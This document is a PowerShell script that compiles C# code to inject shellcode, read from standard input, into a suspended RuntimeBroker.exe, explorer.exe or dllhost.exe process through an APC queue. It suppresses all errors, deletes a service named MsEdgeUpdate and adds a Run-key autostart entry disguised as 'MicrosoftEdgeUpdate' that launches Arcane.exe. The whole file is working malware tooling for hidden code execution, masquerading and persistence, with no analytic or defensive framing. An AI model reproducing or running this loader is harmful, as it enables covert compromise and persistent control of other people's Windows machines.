$ErrorActionPreference = 'SilentlyContinue'
$cs = @'
using System;
using System.Runtime.InteropServices;

public static class Loader {
  [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)] struct SI {
    public uint cb; public string lpReserved; public string lpDesktop; public string lpTitle;
    public uint dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
    public ushort wShowWindow, cbReserved2; public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
  }
  [StructLayout(LayoutKind.Sequential)] struct PI { public IntPtr hProcess; public IntPtr hThread; public uint dwProcessId; public uint dwThreadId; }
  delegate void PAPC(UIntPtr p);

  [DllImport("kernel32", CharSet=CharSet.Unicode, SetLastError=true)] static extern bool CreateProcessW(string app, string cmd, IntPtr pa, IntPtr ta, bool ih, uint fl, IntPtr env, string cwd, ref SI si, out PI pi);
  [DllImport("kernel32", SetLastError=true)] static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, UIntPtr s, uint t, uint p);
  [DllImport("kernel32", SetLastError=true)] static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, UIntPtr n, out UIntPtr w);
  [DllImport("kernel32", SetLastError=true)] static extern uint QueueUserAPC(PAPC f, IntPtr t, UIntPtr d);
  [DllImport("kernel32", SetLastError=true)] static extern uint ResumeThread(IntPtr t);
  [DllImport("kernel32", SetLastError=true)] static extern bool CloseHandle(IntPtr h);

  static bool Host(string host, byte[] sc) {
    var si = new SI(); si.cb = (uint)Marshal.SizeOf(typeof(SI));
    uint flags = 0x4 | 0x08000000 | 0x01000000; PI pi;
    if (!CreateProcessW(host, null, IntPtr.Zero, IntPtr.Zero, false, flags, IntPtr.Zero, null, ref si, out pi)) {
      flags = 0x4 | 0x08000000;
      if (!CreateProcessW(host, null, IntPtr.Zero, IntPtr.Zero, false, flags, IntPtr.Zero, null, ref si, out pi)) return false;
    }
    IntPtr mem = VirtualAllocEx(pi.hProcess, IntPtr.Zero, (UIntPtr)sc.Length, 0x3000, 0x40);
    if (mem == IntPtr.Zero) { CloseHandle(pi.hProcess); CloseHandle(pi.hThread); return false; }
    UIntPtr wrote;
    WriteProcessMemory(pi.hProcess, mem, sc, (UIntPtr)sc.Length, out wrote);
    var d = (PAPC)Marshal.GetDelegateForFunctionPointer(mem, typeof(PAPC));
    QueueUserAPC(d, pi.hThread, UIntPtr.Zero);
    ResumeThread(pi.hThread);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    return true;
  }
  public static bool Run(byte[] sc) {
    try {
      string sys = Environment.SystemDirectory;
      if (Host(sys + "\\RuntimeBroker.exe", sc)) return true;
      if (Host(sys + "\\explorer.exe", sc)) return true;
      return Host(sys + "\\dllhost.exe", sc);
    } catch { return false; }
  }
}
'@
try {
  Add-Type -TypeDefinition $cs -Language CSharp
  $in = [Console]::OpenStandardInput()
  $ms = New-Object System.IO.MemoryStream
  $in.CopyTo($ms)
  [Loader]::Run($ms.ToArray()) | Out-Null
} catch {}
& "$env:SystemRoot\System32\sc.exe" delete MsEdgeUpdate | Out-Null

# persistence
try {
  $runKey = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
  New-Item -Path $runKey -Force | Out-Null
  $exe = Join-Path $env:LOCALAPPDATA "Arcane\Arcane.exe"
  New-ItemProperty -Path $runKey -Name "MicrosoftEdgeUpdate" -Value ("`"" + $exe + "`"") -PropertyType String -Force | Out-Null
} catch {}
